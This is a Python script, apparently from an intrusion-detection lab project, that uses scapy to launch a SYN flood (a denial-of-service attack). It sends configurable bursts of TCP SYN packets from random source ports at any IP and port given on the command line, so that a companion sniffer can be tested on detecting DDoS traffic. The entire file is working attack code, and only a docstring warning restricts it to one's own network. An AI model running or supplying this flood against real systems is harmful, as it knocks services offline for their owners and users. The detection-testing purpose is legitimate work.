"""
RINADS Attack Script — SYN Flood (DDoS Simulation)
====================================================

Sends a rapid burst of TCP SYN packets to a target, simulating a DDoS attack.
The live_capture.py sniffer will detect these as DDoS flows.

USAGE (as Admin):
    python scripts/attacks/syn_flood.py <target_ip>
    python scripts/attacks/syn_flood.py 192.168.43.1 --port 80 --count 500

WARNING: Only use on YOUR OWN isolated network (phone hotspot).
"""

import os
import sys
import time
import argparse
import random

# Fix Windows encoding
if sys.platform == "win32":
    os.environ.setdefault("PYTHONIOENCODING", "utf-8")
    try:
        sys.stdout.reconfigure(encoding="utf-8")
        sys.stderr.reconfigure(encoding="utf-8")
    except Exception:
        pass

try:
    from scapy.all import IP, TCP, send, RandShort
except ImportError:
    print("[!] Scapy not installed. Run: pip install scapy")
    sys.exit(1)

C_RED = "\033[91m"
C_YELLOW = "\033[93m"
C_GREEN = "\033[92m"
C_CYAN = "\033[96m"
C_BOLD = "\033[1m"
C_DIM = "\033[2m"
C_RESET = "\033[0m"


def syn_flood(target, port=80, count=500, rate=0.001):
    """
    Send SYN packets to target:port.

    Args:
        target: Target IP address
        port: Target port (default 80)
        count: Number of SYN packets to send
        rate: Delay between packets in seconds (0.001 = 1ms)
    """
    print(f"\n{C_RED}{C_BOLD}")
    print("=" * 50)
    print("  RINADS Attack: SYN Flood (DDoS)")
    print("=" * 50)
    print(f"{C_RESET}")

    print(f"  {C_CYAN}Target:  {target}:{port}{C_RESET}")
    print(f"  {C_CYAN}Packets: {count}{C_RESET}")
    print(f"  {C_CYAN}Rate:    {rate*1000:.1f}ms interval{C_RESET}")
    print(f"  {C_DIM}Each packet is a TCP SYN from random source port{C_RESET}")
    print()

    # Build packets
    print(f"  {C_YELLOW}Launching SYN flood...{C_RESET}")
    start = time.time()
    sent = 0

    for i in range(count):
        src_port = random.randint(1024, 65535)
        pkt = IP(dst=target) / TCP(sport=src_port, dport=port, flags="S", seq=random.randint(0, 2**32 - 1))

        try:
            send(pkt, verbose=False)
            sent += 1
        except Exception as e:
            if sent == 0:
                print(f"  {C_RED}Error sending packet: {e}{C_RESET}")
                print(f"  {C_DIM}Make sure you're running as Administrator{C_RESET}")
                return
            break

        if rate > 0:
            time.sleep(rate)

        # Progress
        if (i + 1) % 100 == 0:
            elapsed = time.time() - start
            pps = sent / elapsed if elapsed > 0 else 0
            print(f"  {C_DIM}  Sent {sent}/{count} packets ({pps:.0f} pkt/s){C_RESET}")

    elapsed = time.time() - start
    pps = sent / elapsed if elapsed > 0 else 0

    print(f"\n  {C_GREEN}{C_BOLD}SYN flood complete!{C_RESET}")
    print(f"  {C_CYAN}  Sent:     {sent} packets{C_RESET}")
    print(f"  {C_CYAN}  Duration: {elapsed:.1f}s{C_RESET}")
    print(f"  {C_CYAN}  Rate:     {pps:.0f} packets/s{C_RESET}")
    print(f"\n  {C_DIM}Check live_capture.py terminal for DDoS detection alerts{C_RESET}\n")


def main():
    parser = argparse.ArgumentParser(description="RINADS SYN Flood Attack")
    parser.add_argument("target", help="Target IP address (e.g., 192.168.43.1)")
    parser.add_argument("--port", "-p", type=int, default=80, help="Target port (default: 80)")
    parser.add_argument("--count", "-c", type=int, default=500, help="Number of SYN packets (default: 500)")
    parser.add_argument("--rate", "-r", type=float, default=0.002, help="Delay between packets in seconds (default: 0.002)")
    args = parser.parse_args()

    syn_flood(args.target, args.port, args.count, args.rate)


if __name__ == "__main__":
    main()
